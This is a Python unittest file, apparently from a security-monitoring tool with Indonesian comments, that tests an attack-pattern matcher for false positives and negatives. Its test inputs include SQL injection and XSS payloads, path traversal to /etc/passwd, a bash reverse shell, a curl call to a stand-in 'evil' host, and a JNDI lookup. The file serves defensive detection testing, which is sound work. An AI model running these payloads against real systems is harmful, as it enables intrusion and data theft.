"""Uji matcher pola serangan.

Fokus: **negatif harus tetap negatif**. Matcher yang terlalu longgar akan
membanjiri console dengan tuduhan palsu, dan itu lebih buruk daripada tidak
mendeteksi sama sekali.
"""

from __future__ import annotations

import unittest
from datetime import datetime, timedelta, timezone

from secops.engine.detect import run
from secops.engine.matchers import normalize, scan
from secops.envelope import Actor, Network, build

BASE = datetime(2026, 12, 16, 3, 0, 0, tzinfo=timezone.utc)


class NormalizeTests(unittest.TestCase):
    def test_decode_ganda(self):
        self.assertEqual(normalize("%253Cscript%253E"), "<script>")

    def test_fullwidth_dinormalkan(self):
        self.assertIn("SELECT", normalize("ＳＥＬＥＣＴ"))

    def test_komentar_sql_dibuang(self):
        # Bentuk "un/**/ion" menipu filter substring: setelah komentar dibuang
        # ia menjadi "union" dan harus tetap tertangkap.
        self.assertIn("union", normalize("un/**/ion sel/**/ect").lower())

    def test_komentar_sql_sebagai_pemisah_kata(self):
        # "union/**/select" adalah dua token sah di SQL.
        self.assertIn("sqli_strong", scan("1 union/**/select nik from accounts_user"))


class SqliTests(unittest.TestCase):
    def test_union_select(self):
        self.assertIn("sqli_strong", scan("1' UNION SELECT nik FROM accounts_user--"))

    def test_pg_sleep(self):
        self.assertIn("sqli_strong", scan("1; SELECT pg_sleep(5)--"))

    def test_information_schema(self):
        self.assertIn("sqli_strong", scan("x' AND 1=1 UNION SELECT table_name FROM information_schema.tables"))

    def test_stacked_query(self):
        self.assertIn("sqli_strong", scan("1; DROP TABLE accounts_user"))

    def test_kata_union_saja_bukan_sqli(self):
        self.assertNotIn("sqli_strong", scan("serikat union pekerja Indonesia"))

    def test_kalimat_or_biasa_bukan_sqli(self):
        self.assertEqual(scan("tenda black or white"), [])

    def test_weak_perlu_ciri_struktural(self):
        # Tanda kutip tunggal tanpa struktur tambahan tidak cukup.
        self.assertEqual(scan("baju' lengan"), [])


class XssTests(unittest.TestCase):
    def test_script_tag(self):
        self.assertIn("xss_strong", scan("<script>alert(1)</script>"))

    def test_handler_event(self):
        self.assertIn("xss_strong", scan('<img src=x onerror="alert(1)">'))

    def test_javascript_uri(self):
        self.assertIn("xss_strong", scan("javascript:alert(document.cookie)"))

    def test_kurung_biasa_bukan_xss(self):
        self.assertNotIn("xss_strong", scan("harga (per hari) 25.000"))

    def test_teks_dengan_kata_script(self):
        # Kata "script" tanpa tag tidak boleh dianggap XSS.
        self.assertNotIn("xss_strong", scan("script python untuk otomatisasi"))


class TraversalTests(unittest.TestCase):
    def test_dotdot_slash(self):
        self.assertIn("trav_strong", scan("../../etc/passwd"))

    def test_berkas_sistem_langsung(self):
        self.assertIn("trav_strong", scan("/etc/shadow"))

    def test_nama_berkas_berdotted_bukan_traversal(self):
        self.assertNotIn("trav_strong", scan("laporan..final.pdf"))

    def test_parameter_berkas_dengan_slash(self):
        signals = scan("uploads/gambar.png", ["file"])
        self.assertIn("trav_filename", signals)


class RceTests(unittest.TestCase):
    def test_pipe_ke_perintah(self):
        self.assertIn("rce_strong", scan("x; id"))

    def test_substitusi_perintah(self):
        self.assertIn("rce_strong", scan("nama=$(curl http://evil/x)"))

    def test_reverse_shell(self):
        self.assertIn("rce_strong", scan("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"))

    def test_pickle_base64(self):
        self.assertIn("rce_deserialize", scan("gASVLgAAAAAAAAB9lCiMB2NvbW1hbmSU..."))

    def test_jndi(self):
        self.assertIn("rce_jndi", scan("${jndi:ldap://evil/a}"))

    def test_ampersand_biasa_bukan_rce(self):
        self.assertNotIn("rce_strong", scan("Tom & Jerry"))

    def test_tanda_pipa_tanpa_perintah(self):
        self.assertNotIn("rce_strong", scan("ukuran S | M | L"))


class SsrfTests(unittest.TestCase):
    def test_metadata_cloud(self):
        self.assertIn("ssrf_strong", scan("http://169.254.169.254/latest/meta-data/", ["url"]))

    def test_loopback_pada_parameter_url(self):
        self.assertIn("ssrf_strong", scan("http://127.0.0.1:8000/admin/", ["next"]))

    def test_loopback_pada_pencarian_biasa(self):
        self.assertNotIn("ssrf_strong", scan("127.0.0.1", ["q"]))

    def test_skema_file(self):
        self.assertIn("ssrf_strong", scan("file:///etc/passwd", ["url"]))


def _req_event(signals: list[str], offset_s: float = 0, ip: str = "10.5.5.5"):
    return build(
        uid=f"http:{offset_s}",
        kind="http",
        ts=BASE + timedelta(seconds=offset_s),
        event_type="HTTP_4XX",
        status="400",
        actor=Actor(user_id=None),
        network=Network(ip=ip),
        attrs={"signals": signals, "method": "GET"},
    )


class SignalRuleTests(unittest.TestCase):
    def test_inj01_menyala_dari_sinyal(self):
        report = run([_req_event(["sqli_strong"])])
        self.assertIn("INJ-01", {d.rule_id for d in report.detections})

    def test_rce01_menyala_dari_sinyal(self):
        report = run([_req_event(["rce_strong"])])
        self.assertIn("RCE-01", {d.rule_id for d in report.detections})

    def test_tanpa_sinyal_tidak_ada_deteksi(self):
        report = run([_req_event([])])
        self.assertNotIn("INJ-01", {d.rule_id for d in report.detections})

    def test_gugus_berdekatan_digabung(self):
        events = [_req_event(["sqli_strong"], offset_s=i) for i in range(3)]
        report = run(events)
        inj = [d for d in report.detections if d.rule_id == "INJ-01"]
        self.assertEqual(len(inj), 1)
        self.assertEqual(inj[0].count, 3)

    def test_serangan_berbeda_di_path_sama_tidak_dirapatkan(self):
        events = [
            _req_event(["sqli_strong"], offset_s=0),
            _req_event(["xss_strong"], offset_s=0.05),
            _req_event(["trav_strong"], offset_s=0.1),
        ]
        report = run(events)
        ids = {d.rule_id for d in report.detections}
        self.assertEqual({"INJ-01", "XSS-01", "TRAV-01"}, ids & {"INJ-01", "XSS-01", "TRAV-01"})

    def test_detail_menyebut_sinyal(self):
        report = run([_req_event(["sqli_strong"])])
        inj = [d for d in report.detections if d.rule_id == "INJ-01"][0]
        self.assertIn("sqli_strong", inj.detail)


if __name__ == "__main__":  # pragma: no cover
    unittest.main()
